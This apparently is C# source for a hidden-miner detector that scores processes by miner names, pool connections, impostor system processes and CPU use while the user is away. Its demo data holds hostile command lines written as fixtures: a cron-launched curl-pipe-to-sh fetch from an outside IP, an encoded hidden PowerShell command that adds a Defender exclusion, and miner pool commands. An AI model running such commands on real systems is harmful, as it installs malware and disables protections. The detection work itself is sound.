            bool away = idle >= AwayAfter;
            var gpu = src.Gpu();
            double capacity = dt * 1e7 * Math.Max(1, src.Cores);

            Dictionary<int, List<ConnInfo>> net;
            lock (connLock) net = conns;

            var load = new Dictionary<A, double[]>();
            double sum = 0;
            foreach (var p in procs.Values.Concat(gone))
            {
                double pct = usable ? p.Acc / capacity * 100 : 0;
                p.Acc = 0;
                sum += pct;
                if (p.App == null) continue;
                double[] v;
                if (!load.TryGetValue(p.App, out v)) load[p.App] = v = new double[2];
                v[0] += pct;
                double gv;
                if (gpu != null && gpu.TryGetValue(p.S.Pid, out gv)) v[1] += gv;
            }
            gone.Clear();
            if (usable && away) awaySec += dt;

            foreach (var a in apps.Values)
            {
                double[] v;
                if (!load.TryGetValue(a, out v)) v = new double[2];
                if (a.Procs.Count > 0) a.Last = now;
                if (usable)
                {
                    a.Hist.Add(new Pt { T = now, Cpu = Math.Min(100, v[0]), Gpu = Math.Min(100, v[1]) });
                    double coreSec = v[0] / 100 * dt * src.Cores;
                    if (away) { a.AwayCpu += coreSec; a.AwaySec += dt; a.AwayGpu += v[1] / 100 * dt; }
                    else { a.HereCpu += coreSec; a.HereSec += dt; }
                }
                a.Hist.RemoveAll(h => (now - h.T).TotalSeconds > HistorySec);
                foreach (var p in a.Procs)
                {
                    List<ConnInfo> cl;
                    if (!net.TryGetValue(p.S.Pid, out cl)) continue;
                    foreach (var c in cl)
                    {
                        bool web = c.Port == 443 || c.Port == 80;
                        if (ComputeKB.IsPool(c.Host) && !(web && ComputeKB.IsBrowser(a.Exe))) a.Pools.Add(c.Host + ":" + c.Port);
                        else if (ComputeKB.IsStratumPort(c.Port) && !ComputeKB.IsBrowser(a.Exe)) a.OddPorts.Add(c.Port);
                    }
                }
            }
            CheckDodging(now);

            // CPU time that no visible process accounts for.
            long busy = src.BusyTime();
            if (usable && busy >= 0 && lastBusy >= 0)
                unowned.Add(new Pt { T = now, Cpu = Math.Max(0, (busy - lastBusy) / capacity * 100 - sum) });
            lastBusy = busy;
            unowned.RemoveAll(h => (now - h.T).TotalSeconds > HistorySec);

            foreach (var k in apps.Where(x => x.Value.Procs.Count == 0 && (now - x.Value.Last).TotalMinutes > (x.Value.Dodged || x.Value.Pools.Count > 0 || x.Value.AwayCpu > 5 ? 240 : 5)).Select(x => x.Key).ToList())
                apps.Remove(k);

            return Build(now, idle, sum);
        }

        static double Avg(List<Pt> h, DateTime now, bool gpu)
        {
            double s = 0; int n = 0;
            for (int i = h.Count - 1; i >= 0 && (now - h[i].T).TotalSeconds <= WindowSec; i--) { s += gpu ? h[i].Gpu : h[i].Cpu; n++; }
            return n == 0 ? 0 : s / n;
        }

        ComputeSnapshot Build(DateTime now, double idle, double total)
        {
            var snap = new ComputeSnapshot
            {
                TotalCpu = Math.Min(100, total), AwaySeconds = awaySec, IdleNow = idle, HasGpu = src.HasGpu, CanSeeWindows = src.CanSeeWindows,
                WarmingUp = (now - started).TotalSeconds < 50
            };
            if (recheck) { recheck = false; foreach (var a in apps.Values) a.TrustChecked = false; }
            foreach (var a in apps.Values)
            {
                double avg = Avg(a.Hist, now, false), avgG = Avg(a.Hist, now, true);
                bool idCandidate = avg >= 0.5 || avgG >= 2 || a.AwayCpu > 3 || a.AwayGpu > 3 || a.Pools.Count > 0 || a.Dodged ||
                    ComputeKB.IsMinerName(a.Exe) || ComputeKB.HasMinerArgs(a.Cmd) || ComputeKB.IsImpostor(a.Exe, a.Path) || a.WrongParent || a.D.FakeKernelThread || a.D.MemoryOnly;
                if (!idCandidate) continue;
                var c = Judge(a, now, avg, avgG);
                if (c.Verdict == Verdict.Quiet && a.AwayCpu <= 3 && a.AwayGpu <= 3) continue;
                snap.Apps.Add(c);
                if (a.AwayCpu > 0 && !c.IsSelf && c.Vis != Vis.Window)
                {
                    if (c.IsMicrosoft) snap.MicrosoftAwaySec += a.AwayCpu; else snap.OthersAwaySec += a.AwayCpu;
                }
            }

            double un = Avg(unowned, now, false);
            // Lots of short-lived programs (a build, an installer) also leave CPU time without an owner.
            if (unowned.Count >= 25 && un >= 20 && births.Count < 40)
            {
                snap.Apps.Add(new ComputeApp
                {
                    Key = "unaccounted", Name = "CPU use without an owner", Unaccounted = true, Running = true, Verdict = Verdict.Suspicious, Sustained = true, AvgCpu = un, Cpu = unowned.Last().Cpu,
                    CpuHistory = unowned.Select(h => (float)h.Cpu).ToArray(), First = now, Last = now,
                    Reasons = { new Reason(35, "More work than the process list explains", "The processor is busy, but no process admits to it. The usual cause is a driver problem. It's also how a rootkit looks when it hides a miner, so run an offline scan with your antivirus if it doesn't go away.") }
                });
            }
            snap.Apps = snap.Apps.OrderByDescending(x => x.Verdict >= Verdict.Suspicious ? (int)x.Verdict : 0).ThenByDescending(x => Math.Max(x.AvgCpu, x.AvgGpu)).ToList();
            snap.Launches = launches.Select(l => new Launch { First = l.First, Last = l.Last, Name = l.Name, CommandLine = l.CommandLine, Parent = l.Parent, Decoded = l.Decoded, Seconds = l.Seconds, Count = l.Count, Suspicious = l.Suspicious, Why = l.Why })
                .OrderByDescending(l => l.Suspicious).ThenByDescending(l => l.Last).ToList();
            return snap;
        }

        Vis Visibility(A a, out string text)
        {
            text = null;
            if (a.Procs.Any(p => windows.Contains(p.S.Pid))) { text = "Has a window open"; return Vis.Window; }
            Vis best = Vis.None;
            foreach (var p in a.Procs)
            {
                var ev = src.LaunchEvidence(p.S, p.D);
                if (ev == Vis.Terminal) { text = "Running in a terminal"; return Vis.Terminal; }
                if (ev == Vis.Launched && best < Vis.Launched) { best = Vis.Launched; text = "Started from the app menu"; }
                var q = p;
                for (int i = 0; i < 8; i++)
                {
                    q = Parent(q);
                    if (q == null || ComputeKB.IsShell(q.S.Name)) break;
                    if (!windows.Contains(q.S.Pid)) continue;
                    bool term = ComputeKB.IsTerminal(q.S.Name) || ComputeKB.IsMinerName(q.S.Name);
                    if (term) { text = "Started from " + q.S.Name; return Vis.Terminal; }
                    if (best < Vis.Parent) { best = Vis.Parent; text = "Started by " + q.S.Name + ", which has a window open"; }
                    break;
                }
            }
            if (best < Vis.Tray && src.HasTrayIcon(a.Path)) { best = Vis.Tray; text = "Has an icon next to the clock"; }
            return best;
        }

        ComputeApp Judge(A a, DateTime now, double avg, double avgG)
        {
            if (!a.Described && a.Sample != null)
            {
                a.Described = true;
                var f = src.Describe(a.Sample, a.D);
                if (f != null) { a.Name = f.Name; a.Publisher = f.Publisher; a.OriginalName = f.OriginalName; }
            }
            string visText;
            var vis = Visibility(a, out visText);
            var last = a.Hist.Count > 0 ? a.Hist[a.Hist.Count - 1] : new Pt();
            bool sustained = a.Hist.Count >= 20 && (now - a.First).TotalSeconds >= 40 && (avg >= HeavyCpu || avgG >= 10);
            string setting; bool shares;
            string about = ComputeKB.Explain(a.Exe, a.Path, a.D.Services, out setting, out shares);
            bool impostor = ComputeKB.IsImpostor(a.Exe, a.Path);
            bool self = a.Procs.Any(p => p.S.Pid == selfPid);
            var c = new ComputeApp
            {
                Key = a.Key, ExePath = a.Path, ExeName = a.Exe, Name = !string.IsNullOrEmpty(a.D.ServiceDisplay) ? a.D.ServiceDisplay : (string.IsNullOrEmpty(a.Name) ? a.Exe : a.Name),
                Publisher = a.Publisher, Services = a.D.Services, ServiceDisplay = a.D.ServiceDisplay, CommandLine = a.Cmd, StartedBy = a.StartedBy, Vis = vis, VisText = visText,
                Running = a.Procs.Count > 0, Sustained = sustained, Cpu = last.Cpu, Gpu = last.Gpu, AvgCpu = avg, AvgGpu = avgG, AwayCpuSec = a.AwayCpu, HereCpuSec = a.HereCpu, AwayGpuSec = a.AwayGpu,
                CpuHistory = a.Hist.Select(h => (float)h.Cpu).ToArray(), GpuHistory = a.Hist.Select(h => (float)h.Gpu).ToArray(),
                First = a.First, Last = a.Last, IsSelf = self, Explanation = about, SettingId = setting, Procs = a.Procs.Select(p => p.S).ToList(),
                IsMicrosoft = !src.IsLinux && !impostor && (ComputeKB.InWindowsFolder(a.Path) || (a.Publisher ?? "").StartsWith("Microsoft", StringComparison.OrdinalIgnoreCase) || a.Path == null && ComputeKB.IsEssential(a.Exe)),
            };
            c.CanStop = c.Running && !self && (impostor || a.WrongParent || !ComputeKB.IsEssential(a.Exe));
            if (self) { c.Verdict = Verdict.Yours; c.VisText = "This is Telemetry Radar"; return c; }

            // ---- what it looks like
            var r = c.Reasons;
            string mn = ComputeKB.IsMinerName(a.Exe) ? a.Exe : ComputeKB.IsMinerName(a.OriginalName) ? a.OriginalName : ComputeKB.IsMinerName((a.Name ?? "").Split(' ')[0]) ? a.Name : null;
            if (mn != null) r.Add(new Reason(60, "It's a known mining program", mn.Equals(a.Exe) ? "The file name is that of a well-known crypto miner." : "The file was renamed to " + a.Exe + ", but inside it still says it's " + mn + "."));
            // A shell or search tool can merely mention mining options in its text, so those only count when it also works hard.
            bool onlyText = ComputeKB.IsScriptHost(a.Exe, src.IsLinux) || ComputeKB.IsTerminal(a.Exe) || avg < 0.3 && avgG < 1 && mn == null && a.Pools.Count == 0;
            if (ComputeKB.HasMinerArgs(a.Cmd) && (!onlyText || sustained)) r.Add(new Reason(60, "It was started with mining settings", "Its command contains options that only crypto miners use."));
            if (a.Pools.Count > 0) r.Add(new Reason(60, "It talks to a mining pool", "Connected to " + string.Join(", ", a.Pools.Take(3)) + ", which hands out mining work."));
            c.IsMiner = r.Count > 0;

            bool ownedStrong = vis >= Vis.Terminal || (vis == Vis.Launched && !src.CanSeeWindows);
            bool hidden = vis == Vis.None;
            if (!a.TrustChecked)
            {
                a.TrustChecked = true;
                string fp;
                lock (trusted) if (!trusted.TryGetValue(a.Key, out fp)) fp = null;
                a.Trusted = fp != null && fp == src.Fingerprint(a.Path);
            }

            if (impostor) r.Add(new Reason(45, "It pretends to be part of Windows", "The real " + a.Exe + " lives in the Windows folder. This one runs from somewhere else."));
            if (a.WrongParent) r.Add(new Reason(45, "It isn't a real Windows service", "Windows starts svchost.exe in one specific way. This copy was started by something else, which is how malware hides inside it."));
            if (a.D.FakeKernelThread) r.Add(new Reason(45, "It pretends to be part of the Linux kernel", "Its name looks like a kernel task, but it's an ordinary program."));
            if (a.D.MemoryOnly) r.Add(new Reason(30, "It has no file on disk", "It was started straight from memory, which makes it hard to find and remove."));
            if (vis < Vis.Parent)
            {
                if (a.Dodged) r.Add(new Reason(40, "It went quiet when you opened Task Manager", "It was working hard, then dropped to almost nothing within seconds of a system monitor opening. Hidden miners do this so you don't notice them."));
                if (shares) r.Add(new Reason(20, "It shares your computer with others", about));
                if (sustained && about == null || sustained && shares) r.Add(new Reason(hidden ? 20 : 5, "It works hard without a window", "It has used " + Load(avg, avgG) + " for the last minute" + (hidden ? ", and nothing on screen shows that it's running." : ".")));
                if (sustained && ComputeKB.IsSmallTool(a.Exe) && !impostor) r.Add(new Reason(30, "This tool should need almost no power", a.Exe + " is a small Windows tool. Malware often starts one and swaps its own code in."));
                if (sustained && a.OddPorts.Count > 0 && a.Pools.Count == 0) r.Add(new Reason(20, "It uses a connection that miners often use", "Port " + string.Join(", ", a.OddPorts.Take(3)) + " is common for mining pools, although other programs use it too."));
                double awayPct = a.AwaySec > 0 ? a.AwayCpu / a.AwaySec / src.Cores * 100 : 0, herePct = a.HereSec > 0 ? a.HereCpu / a.HereSec / src.Cores * 100 : 0;
                if (about == null && a.AwaySec > 240 && a.HereSec > 240 && awayPct >= HeavyCpu && herePct < awayPct * 0.15)
                    r.Add(new Reason(20, "It works only while you're away", "On average it used " + awayPct.ToString("0") + "% of the processor while you were away and " + herePct.ToString("0.#") + "% while you were here."));
                if (r.Count > 0)
                {
                    if (!a.SignChecked) { a.SignChecked = true; a.Signed = ComputeKB.InWindowsFolder(a.Path) ? null : src.IsSigned(a.Path); }
                    if (a.Signed == false) r.Add(new Reason(10, "It isn't signed", "No company has put a valid digital signature on this file, so there's no proof of who made it."));
                    if (a.Signed != true && ComputeKB.IsOddFolder(a.Path)) r.Add(new Reason(15, "It runs from an unusual folder", "Programs you install normally don't live in " + Folder(a.Path) + "."));
                    if (a.D.Deleted && !a.D.MemoryOnly) r.Add(new Reason(10, "Its file was deleted while it runs", "This happens after an update, but also when a program covers its tracks."));
                }
            }

            // ---- verdict
            int score = r.Sum(x => x.Weight);
            if (a.Trusted) { c.Trusted = true; c.Verdict = Verdict.Yours; return c; }
            bool pretends = impostor || a.WrongParent || a.D.FakeKernelThread || a.D.MemoryOnly;
            if (c.IsMiner && ownedStrong && !pretends) c.Verdict = Verdict.Yours;
            else if (c.IsMiner && vis == Vis.Tray && !pretends) c.Verdict = Verdict.Suspicious;
            else if (score >= 60 && r.Any(x => x.Weight >= 40)) c.Verdict = Verdict.Danger; // behaviour alone is never enough for red
            else if (score >= 35) c.Verdict = Verdict.Suspicious;
            else if (vis >= Vis.Tray || vis == Vis.Launched) c.Verdict = Verdict.Yours;
            else if (about != null) c.Verdict = Verdict.Known;
            else if (avg >= 0.5 || avgG >= 2 || a.AwayCpu > 3 || a.AwayGpu > 3) c.Verdict = Verdict.Background;
            if (!c.Running && !c.Flagged) c.Verdict = Verdict.Quiet;
            return c;
        }

        static string Folder(string path)
        {
            int i = path.LastIndexOfAny(new[] { '\\', '/' });
            return i > 0 ? path.Substring(0, i) : path;
        }

        public static string Load(double cpu, double gpu)
        {
            string c = (cpu >= 9.95 ? cpu.ToString("0") : cpu.ToString("0.#")) + "% of the processor", g = gpu.ToString("0") + "% of the graphics card";
            return gpu >= 2 ? (cpu >= 1 ? c + " and " + g : g) : c;
        }
    }

    // ===================================================================== demo data
    /// <summary>A made-up computer with a hidden miner, used by --demo.</summary>
    public class DemoComputeSource : IComputeSource
    {
        public class DProc
        {
            public int Pid, Ppid; public string Name, Path, Cmd, Pub, Friendly, Svc, SvcName, Original; public bool Window, Terminal; public bool? Signed = true;
            public Func<double, bool, double> Cpu = (t, away) => 0, Gpu = (t, away) => 0; // seconds since start, away -> percent
            public double From, To = 1e9; public double Used;
        }
        public readonly List<DProc> All = new List<DProc>();
        public readonly HashSet<string> Tray = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
        readonly List<ProcSample> startedNow = new List<ProcSample>();
        public Func<double, bool> Away = t => t >= 200 && t < 700;
        public double ExtraBusy; // percent that no process accounts for
        double t0 = -1, t, lastT, busy;
        DateTime origin;
        public bool IsLinux { get; private set; }
        public int Cores { get { return 8; } }
        public bool CanSeeWindows { get { return true; } }
        public bool HasGpu { get { return true; } }

        public DemoComputeSource(bool linux, bool empty = false)
        {
            IsLinux = linux;
            if (empty) return;
            var rnd = new Random(5);
            Func<double, double, Func<double, bool, double>> around = (v, j) => (x, away) => Math.Max(0, v + (rnd.NextDouble() - 0.5) * j);
            if (linux)
            {
                Add(1, 0, "systemd", "/usr/lib/systemd/systemd", null);
                Add(900, 1, "gnome-shell", "/usr/bin/gnome-shell", null).Cpu = around(2, 2);
                Add(1200, 1, "firefox", "/usr/lib/firefox/firefox", null, "Mozilla", "Firefox", true).Cpu = around(6, 5);
                Add(1300, 1, "gnome-terminal-server", "/usr/libexec/gnome-terminal-server", null, null, "Terminal", true);
                Add(1310, 1300, "make", "/usr/bin/make", "make -j4", null, "make").Cpu = around(11, 6);
                Add(1400, 1, "localsearch-3", "/usr/libexec/localsearch-3", null, null, "File indexer").Cpu = (x, away) => away ? 9 : 0.6;
                var h = Add(6666, 1, "kworker/u8:3", "/dev/shm/.x/kworker", "/dev/shm/.x/kworker -o pool.supportxmr.com:3333 --donate-level 1 --cpu-max-threads-hint 40", null, "kworker/u8:3");
                h.Cpu = around(38, 4); h.Signed = null;
                Add(6700, 1, "cron", "/usr/sbin/cron", null);
                var d = Add(6701, 6700, "sh", "/usr/bin/sh", "/bin/sh -c curl -fsSL http://203.0.113.9/x.sh | sh"); d.From = 640; d.To = 641;
                return;
            }
            Add(4, 0, "System", null, null).Cpu = around(0.7, 0.5);
            Add(700, 600, "services.exe", @"C:\Windows\System32\services.exe", null);
            Add(900, 800, "explorer.exe", @"C:\Windows\explorer.exe", null, "Microsoft Corporation", "Windows Explorer", true).Cpu = around(0.6, 0.6);
            Svc(1000, "schedule", "Task Scheduler").Cpu = around(0.1, 0.1);
            Svc(1010, "diagtrack", "Connected User Experiences and Telemetry").Cpu = (x, away) => away ? 3.1 : 0.4;
            Svc(1020, "dosvc", "Delivery Optimization").Cpu = (x, away) => away ? 2.2 : 0.2;
            Add(1100, 900, "chrome.exe", @"C:\Program Files\Google\Chrome\Application\chrome.exe", null, "Google LLC", "Google Chrome", true).Cpu = around(5, 4);
            var game = Add(1200, 900, "blender.exe", @"C:\Program Files\Blender Foundation\Blender\blender.exe", null, "Blender Foundation", "Blender", true);
            game.Cpu = around(14, 6); game.Gpu = around(35, 10);
            Add(1300, 900, "discord.exe", @"C:\Users\You\AppData\Local\Discord\Discord.exe", null, "Discord Inc.", "Discord").Cpu = around(1.6, 1);
            Tray.Add(@"C:\Users\You\AppData\Local\Discord\Discord.exe");
            var xm = Add(1400, 900, "xmrig.exe", @"C:\Tools\xmrig\xmrig.exe", @"xmrig.exe -o stratum+tcp://pool.example:3333 -u wallet", "www.xmrig.com", "XMRig miner", true);
            xm.Cpu = around(8, 2); xm.Signed = false;
            Add(1500, 700, "MsMpEng.exe", @"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe", null, "Microsoft Corporation", "Antimalware Service Executable").Cpu = (x, away) => away ? 7 : 1.1;
            Add(1600, 700, "SearchIndexer.exe", @"C:\Windows\System32\SearchIndexer.exe", null, "Microsoft Corporation", "Microsoft Windows Search Indexer").Cpu = (x, away) => away ? 5 : 0.7;
            Add(1700, 1000, "CompatTelRunner.exe", @"C:\Windows\System32\CompatTelRunner.exe", null, "Microsoft Corporation", "Microsoft Compatibility Telemetry").Cpu = (x, away) => away ? 12 : 2.4;
            var bad = Add(6660, 1000, "svchost.exe", @"C:\Users\You\AppData\Roaming\WinHost\svchost.exe", @"C:\Users\You\AppData\Roaming\WinHost\svchost.exe --donate-level 1 --cpu-max-threads-hint=30 -o pool.supportxmr.com:443", null, "Host Process");
            bad.Cpu = around(24, 3); bad.Signed = false; bad.Original = "xmrig.exe";
            var up = Add(6670, 1000, "updater64.exe", @"C:\ProgramData\SysHelper\updater64.exe", null, null, "updater64");
            up.Cpu = (x, away) => away ? 21 + rnd.NextDouble() * 3 : x > 700 ? 6.5 + rnd.NextDouble() : 0.6; up.Signed = false;
            var ps = Add(6680, 1000, "powershell.exe", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -w hidden -enc " + Convert.ToBase64String(Encoding.Unicode.GetBytes(@"Add-MpPreference -ExclusionPath C:\Users\You\AppData\Roaming\WinHost")));
            ps.From = 610; ps.To = 611;
            var cm = Add(6690, 1000, "cmd.exe", @"C:\Windows\System32\cmd.exe", @"cmd.exe /c schtasks /run /tn ""OneDrive Reporting Task""");
            cm.From = 730; cm.To = 731;
        }

        DProc Svc(int pid, string svc, string name)
        {
            var d = Add(pid, 700, "svchost.exe", @"C:\Windows\System32\svchost.exe", null, "Microsoft Corporation", name);
            d.Svc = svc; d.SvcName = name;
            return d;
        }

        public DProc Add(int pid, int ppid, string name, string path, string cmd, string pub = null, string friendly = null, bool window = false)
        {
            var d = new DProc { Pid = pid, Ppid = ppid, Name = name, Path = path, Cmd = cmd, Pub = pub, Friendly = friendly, Window = window };
            All.Add(d);
            return d;
        }

        public List<ProcSample> Snapshot(DateTime now, bool full)
        {
            if (t0 < 0) { origin = now; t0 = 0; }
            t = (now - origin).TotalSeconds;
            double dt = t - lastT;
            bool away = Away(t);
            foreach (var p in All.Where(On)) { double u = p.Cpu(t, away) / 100 * dt * Cores * 1e7; p.Used += u; busy += u; }
            busy += ExtraBusy / 100 * dt * Cores * 1e7;
            lastT = t;
            return All.Where(On).Select(p => new ProcSample { Pid = p.Pid, Ppid = p.Ppid, Name = p.Name, Start = 1 + (long)p.From, Cpu = (long)p.Used }).ToList();
        }
        bool On(DProc p) { return t >= p.From && t < p.To; }
        DProc Get(int pid) { return All.First(p => p.Pid == pid); }
        public ProcDetails Details(ProcSample s)
        {
            var p = Get(s.Pid);
            return new ProcDetails { Path = p.Path, CommandLine = p.Cmd, Services = p.Svc, ServiceDisplay = p.SvcName, FakeKernelThread = p.Name.StartsWith("kworker") && p.Path != null };
        }
        public AppFacts Describe(ProcSample s, ProcDetails d) { var p = Get(s.Pid); return new AppFacts { Name = p.Friendly, Publisher = p.Pub, OriginalName = p.Original }; }
        public HashSet<int> WindowPids() { return new HashSet<int>(All.Where(p => p.Window).Select(p => p.Pid)); }
        public Vis LaunchEvidence(ProcSample s, ProcDetails d) { return Get(s.Pid).Terminal ? Vis.Terminal : Vis.None; }
        public bool HasTrayIcon(string path) { return path != null && Tray.Contains(path); }
        public Dictionary<int, double> Gpu() { bool away = Away(t); return All.Where(On).ToDictionary(p => p.Pid, p => p.Gpu(t, away)); }
        public double IdleSeconds(DateTime now) { return Away((now - origin).TotalSeconds) ? 400 : 3; }
        public long BusyTime() { return (long)busy; }
        public void QueueStarted(ProcSample s) { startedNow.Add(s); }
        public List<ProcSample> DrainStarted() { var l = startedNow.ToList(); startedNow.Clear(); return l; }
        public int CountStarted() { return -1; }
        public bool? IsSigned(string path) { var p = All.FirstOrDefault(x => x.Path == path); return p == null ? null : p.Signed; }
        public string Fingerprint(string path) { return "demo:" + path; }
        public List<string> FindAutostart(string path)
        {
            return path != null && path.Contains("WinHost") ? new List<string> { "Scheduled task: \\Microsoft\\Windows\\WinHostUpdate" } :
                   path != null && path.Contains("/dev/shm") ? new List<string> { "Your crontab: @reboot /dev/shm/.x/kworker" } : new List<string>();
        }
        public bool Kill(ProcSample p, out string error) { error = null; Get(p.Pid).To = t; return true; }
        public void Dispose() { }
    }
}
